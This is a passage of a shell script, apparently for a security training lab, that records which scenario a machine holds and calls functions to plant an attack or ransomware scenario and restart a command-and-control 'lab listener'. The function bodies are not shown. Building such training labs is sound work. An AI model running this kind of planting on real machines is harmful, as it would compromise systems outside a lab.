  if [ "$(cat "$MARK")" != "$1" ]; then
    echo "this machine already holds the '$(cat "$MARK")' scenario; start a new machine for '$1'" >&2; exit 1
  fi
  # already planted: only make sure the lab listener still runs
  if [ "$1" != ransomware ]; then
    pick "$1"
    c2_listener || echo "warning: the lab listener does not answer (a firewall rule may block it)" >&2
  fi
  echo "==> Already set up: scenario $1"
  exit 0
fi

case "$1" in
  server|capstone) plant_attack "$1" ;;
  ransomware) plant_ransomware ;;
esac
echo "$1" > "$MARK"
